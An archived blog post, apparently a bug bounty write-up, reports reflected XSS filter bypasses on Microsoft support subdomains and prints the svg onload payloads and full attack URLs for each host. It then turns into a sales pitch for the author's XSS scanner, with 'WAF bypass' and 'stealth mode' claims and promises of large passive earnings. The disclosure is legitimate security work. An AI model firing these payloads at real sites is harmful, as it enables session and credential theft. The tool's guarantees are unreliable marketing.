# Discovering 10 XSS Vulnerabilities

- **Source URL:** https://ibrahimxss.medium.com/discovering-10-xss-vulnerabilities-my-journey-into-microsofts-support-platforms-b19c4e520c90?source=rss------bug_bounty-5
- **Fetched from:** https://web.archive.org/web/20240812170659/https://ibrahimxss.medium.com/discovering-10-xss-vulnerabilities-my-journey-into-microsofts-support-platforms-b19c4e520c90
- **Fetched:** 2026-12-11
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/6408 (id 6408)
- **Method:** wayback-machine-snapshot readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
# Discovering 10 XSS Vulnerabilities: My Journey into Microsoft’s Support Platforms

# The Beginning

On an ordinary day, my curiosity led me to explore Microsoft’s platforms, specifically focusing on potential vulnerabilities in the “Office” and Microsoft domains. I embarked on a meticulous journey to uncover hidden security flaws that could pose significant risks to users.

# The Exploration

## Collecting Microsoft Domains

I started by collecting all Microsoft domains, initially performing a brute force search. During this process, I stumbled upon a domain: `https://int.support.services.microsoft.com`. Intrigued, I decided to delve deeper.

1. **Logging In:**

- Navigate to [https://int.support.services.microsoft.com](https://int.support.services.microsoft.com)
- Log in with your profile.

**2. Testing the Search Field:**

- I typed “ibrahim” in the search field and viewed the source page.
- Observed that the word “ibrahim” was reflected as “Search results for ‘ibrahim’”.

**3. Experimenting with Different Characters:**

- I typed `ibrahim">` and noticed the reflection in the form `'ibrahim">'`, indicating that Microsoft filters my payload into HTML and ASCII.

# The Breakthrough

After some time researching, I managed to bypass this encryption and escape using a unique payload: `"><svg+onload=alert`"1)`. This became evident as Microsoft filters the payload into HTML and ASCII.

## Reviewing Related Microsoft Domains

I then reviewed all Microsoft domains related to “support” and identified several:

```
support-uat.microsoft.com
int.support.services.microsoft.com
prod.support.services.microsoft.com
wus.prod.support.services.microsoft.com
ea.prod.support.services.microsoft.com
eus.prod.support.services.microsoft.com
frc.prod.support.services.microsoft.com
sea.prod.support.services.microsoft.com
weu.prod.support.services.microsoft.com
cus.prod.support.services.microsoft.com
```
LINKS:


1. https://support-uat.microsoft.com/search/results?query=%22%3E%3Csvg+onload%3Dalert%26amp%3Bamp%3B%23x00000040%221%22%29%3E%09&isEnrichedQuery=false  


2. https://int.support.services.microsoft.com/results?query=%22%3E%3Csvg+onload%3Dalert%26amp%3Bamp%3B%23x00000040%221%22%29%3E%09&isEnrichedQuery=false


3. https://prod.support.services.microsoft.com/results?query=%22%3E%3Csvg+onload%3Dalert%26amp%3Bamp%3B%23x00000040%221%22%29%3E%09&isEnrichedQuery=false


4. https://wus.prod.support.services.microsoft.com/results?query=%22%3E%3Csvg+onload%3Dalert%26amp%3Bamp%3B%23x00000040%221%22%29%3E%09&isEnrichedQuery=false


5. https://ea.prod.support.services.microsoft.com/results?query=%22%3E%3Csvg+onload%3Dalert%26amp%3Bamp%3B%23x00000040%221%22%29%3E%09&isEnrichedQuery=false


6. https://eus.prod.support.services.microsoft.com/search/results?query=%22%3E%3Csvg+onload%3Dalert%26amp%3Bamp%3B%23x00000040%221%22%29%3E%09&isEnrichedQuery=false


7. https://frc.prod.support.services.microsoft.com/search/results?query=%22%3E%3Csvg+onload%3Dalert%26amp%3Bamp%3B%23x00000040%221%22%29%3E%09&isEnrichedQuery=false


8. https://sea.prod.support.services.microsoft.com/search/results?query=%22%3E%3Csvg+onload%3Dalert%26amp%3Bamp%3B%23x00000040%221%22%29%3E%09&isEnrichedQuery=false


9. https://weu.prod.support.services.microsoft.com/search/results?query=%22%3E%3Csvg+onload%3Dalert%26amp%3Bamp%3B%23x00000040%221%22%29%3E%09&isEnrichedQuery=false


10. https://cus.prod.support.services.microsoft.com/search/results?query=%22%3E%3Csvg+onload%3Dalert%26amp%3Bamp%3B%23x00000040%221%22%29%3E%09&isEnrichedQuery=false

**PAYLOADS**:

```
"><svg+onload=alert&#x60"1 
"><svg+onload=alert&#x2B"1 
"><svg+onload=alert&#x5C"1 
"><svg+onload=alert&#x99"1 
"><svg+onload=alert&#x92"1 
"><svg onload=alert&#x27;#x00000040"1")> 
"><svg+onload=alert&#x8F"1 
"><SVG ONLOAD=alert(document.domain)> 
"><svg+onload=alert&#x45"1 
"><svg onload=alert@"1")> 
```
# Security Impact on Microsoft

**Exposure of Sensitive Data:** By bypassing ASCII and HTML encoding, an attacker can inject malicious scripts into Microsoft’s web platforms. This vulnerability allows attackers to execute unauthorized actions on behalf of users, potentially exposing sensitive data such as user credentials, personal information, and internal communications.

**Cross-Site Scripting (XSS) Attacks:** The ability to bypass encoding mechanisms leads to successful XSS attacks. These attacks can be used to steal session tokens, manipulate web content, or redirect users to malicious websites. XSS vulnerabilities compromise the integrity and security of user sessions and can lead to data breaches.

**IMPACT:**

- Bypassing filters
- Affected hundreds of domains over Microsoft Platforms
- Reflected XSS
- Business continuity risk
- Reputation damage

By addressing these issues promptly, Microsoft can enhance the security of its applications, protect its users, and maintain trust in its brand. For further clarity, I have attached images and videos illustrating the exploitation of these vulnerabilities. If you have any questions or require additional information, feel free to contact me on my *Linkedin profile:*

**Proof of Concept:**

# #IBRAHIMXSS Tool Presentation

**🚀 Unlock the Power of XSS Vulnerability Detection with IBRAHIMXSS!🚀**

Discover the cutting-edge features of #**IBRAHIMXSS**:

With features like:

✅ Zero False Positives

💡 Unique Innovation

🎯 Flexible Detection Modes

🔗 POST and GET Requests

🌐 DOM-Based XSS

🔍 Path-Based Analysis

📱 JSON Web Apps

📊 Exportable Reports

🔓 WAF Bypass

🕵️♂️ Stealth Mode

💼 Efficiency

💥 Over 2500 Encoded Payloads

🛠️ Lab-Tested and Field-Ready

🔄 Multi-threading

⏳ Customizable Delay

⚡️ Scans 2500 payloads on 1 URL in only 15 seconds! ⚡️🔥

🔌 XSS into all kinds of extensions

🔒 Secure and Reliable

🌟 Continuous Updates

📈 High Performance

🔄 Automated Scanning

🔍 Accurate Detection Algorithms

🔧 Easy Configuration

📂 Support for Various Web Technologies

🚀 Rapid Deployment

🔎 Advanced Search and Filter Options

🔧 Customizable Payloads

## ✅ Zero False Positives

Say goodbye to the noise. The **#IBRAHIMXSS** Tool is engineered to deliver **zero false positives**, ensuring that every alert is a genuine threat. Trust in its accuracy and save valuable time by focusing only on real vulnerabilities.

## 💡 Unique Innovation

Harness the power of **unique innovation** that drives the **#IBRAHIMXSS** Tool. It integrates advanced algorithms and techniques that you won’t find anywhere else, giving you a cutting-edge advantage in identifying and mitigating XSS vulnerabilities.

## 🎯 Flexible Detection Modes

Adapt to any scenario with **flexible detection modes**. Whether you need to scan quickly or perform a deep analysis, the **#IBRAHIMXSS** Tool offers customizable options to fit your specific needs and ensure comprehensive coverage.

## 🔗 POST and GET Requests

Thoroughly test your web applications with support for both **POST and GET requests**. This ensures that every potential entry point for XSS attacks is examined, providing robust security for your web properties.

## 🌐 DOM-Based XSS

Stay ahead of attackers with the ability to detect **DOM-based XSS vulnerabilities**. The **#IBRAHIMXSS** Tool delves into client-side scripts, identifying threats that traditional tools often miss.

## 🔍 Path-Based Analysis

Benefit from **path-based analysis** that tracks how data flows through your application. This allows for pinpoint detection of vulnerabilities, ensuring no critical paths are left unchecked.

## 📱 JSON Web Apps

In the era of dynamic web applications, the **#IBRAHIMXSS** Tool excels at scanning **JSON Web Apps**. It understands and parses JSON, detecting vulnerabilities in modern web architectures.

## 📊 Exportable Reports

Communicate findings effectively with **exportable reports**. Share detailed, professional reports with stakeholders, demonstrating the thoroughness and effectiveness of your security efforts.

## 🔓 WAF Bypass

Overcome the barriers of Web Application Firewalls with **WAF bypass** capabilities. The **#IBRAHIMXSS** Tool is designed to evade WAF protections, ensuring a true assessment of your web security.

## 🕵️♂️ Stealth Mode

Operate under the radar with **stealth mode**. Conduct scans discreetly without alerting potential intruders, maintaining the element of surprise and security.

## 💼 Efficiency

Experience unmatched **efficiency** in your security processes. The **#IBRAHIMXSS** Tool maximizes productivity, allowing you to secure your applications faster and with greater accuracy.

## 💥 Over 2500 Encoded Payloads

Leverage the power of **over 2500 encoded payloads** to test a wide range of XSS attack vectors. This comprehensive approach ensures no stone is left unturned in your security assessments.

## 🛠️ Lab-Tested and Field-Ready

Rest assured with a tool that is **lab-tested and field-ready**. The **#IBRAHIMXSS** Tool has been rigorously tested in both controlled environments and real-world scenarios, guaranteeing its reliability and effectiveness.

## 🔄 Multi-threading

Speed up your scanning process with **multi-threading**. The **#IBRAHIMXSS** Tool efficiently utilizes system resources, allowing for concurrent scanning and faster results.

## ⏳ Customizable Delay

Tailor your scans with **customizable delay** settings. Control the pacing of your tests to match your specific environment and requirements, ensuring optimal performance and accuracy.

## ⚡️ Scans 2500 Payloads on 1 URL in Only 15 Seconds! ⚡️🔥

Achieve unparalleled speed with the ability to **scan 2500 payloads on 1 URL in just 15 seconds**. This blazing-fast performance sets a new standard in web security, enabling rapid and thorough assessments.

## 🔌 XSS into all kinds of extensions🔌

Expand your security coverage with XSS detection into all kinds of URL extensions. The **#IBRAHIMXSS** Tool supports testing XSS vulnerabilities in various URL extensions, such as changing `login.php` to test payloads like `{payload}.php`. This ensures comprehensive testing across different file types and URL structures.

## 🔒 Secure and Reliable🔒

Rely on a tool designed with security and reliability at its core. The **#IBRAHIMXSS** Tool employs robust security measures to ensure your data and processes remain protected, providing peace of mind as you test for vulnerabilities.

## 🌟 Continuous Updates🌟

Stay ahead of evolving threats with continuous updates. The **#IBRAHIMXSS** Tool is regularly updated with the latest techniques and payloads, ensuring it remains effective against the newest vulnerabilities and attack vectors.

## 📈 High Performance📈

Experience top-tier performance with the **#IBRAHIMXSS** Tool. Optimized for speed and efficiency, it delivers rapid and accurate results, allowing you to secure your applications without compromising on performance.

## 🔄 Automated Scanning🔄

Automate your security processes with ease. The **#IBRAHIMXSS** Tool supports fully automated scanning, enabling you to schedule regular scans and maintain continuous security monitoring with minimal manual intervention.

## 🔍 Accurate Detection Algorithms🔍

Benefit from precise and reliable vulnerability detection. The **#IBRAHIMXSS** Tool uses advanced algorithms to accurately identify XSS vulnerabilities, minimizing false positives and ensuring thorough coverage.

## 🔧 Easy Configuration🔧

Set up and start scanning quickly with easy configuration options. The **#IBRAHIMXSS** Tool offers user-friendly settings and intuitive controls, making it accessible even for those new to web security testing.

## 📂 Support for Various Web Technologies📂

Ensure comprehensive security across different platforms. The **#IBRAHIMXSS** Tool supports a wide range of web technologies, providing versatile scanning capabilities for diverse web environments.

## 🚀 Rapid Deployment🚀

Deploy the **#IBRAHIMXSS** Tool swiftly and efficiently. Its straightforward installation process and minimal setup requirements mean you can start securing your applications in no time.

## 🔎 Advanced Search and Filter Options🔎

Streamline your analysis with advanced search and filter options. The **#IBRAHIMXSS** Tool allows you to quickly locate specific vulnerabilities and focus on the most critical issues, enhancing your productivity and effectiveness.

## 🔧 Customizable Payloads🔧

Customize your testing with tailored payloads. The **#IBRAHIMXSS** Tool supports the creation and use of custom payloads, allowing you to adapt your scans to specific needs and scenarios for more precise vulnerability detection.

# Proven Performance in Bug Bounty Platforms

The **#IBRAHIMXSS Tool** has been proven on tens of bug bounty platforms, including Microsoft. In just 2 months, I discovered over 30 XSS vulnerabilities using this tool. Imagine the potential earnings: bug bounty platforms pay between $500 and $3000 for XSS findings. By investing a modest amount between $20 to $70 in this tool, you can earn tens of thousands of dollars. It’s a smart investment for passive income. Simply collect URLs, run the tool overnight, and wake up to results in the morning. That’s how I’ve been doing it, and now you can too.

Remember how many bug bounty platforms there are, and if you find just one XSS vulnerability on each of these platforms, you could earn over $100k in a year by focusing clearly and testing all possible inputs and fields. You can be confident that if there is an XSS vulnerability, this tool will find it. You will be sure that it will find it.

Embrace the future of web security with the #IBRAHIMXSS Tool and elevate your vulnerability detection to new heights. Don’t just secure your web applications — dominate the landscape with the most advanced XSS tool available.
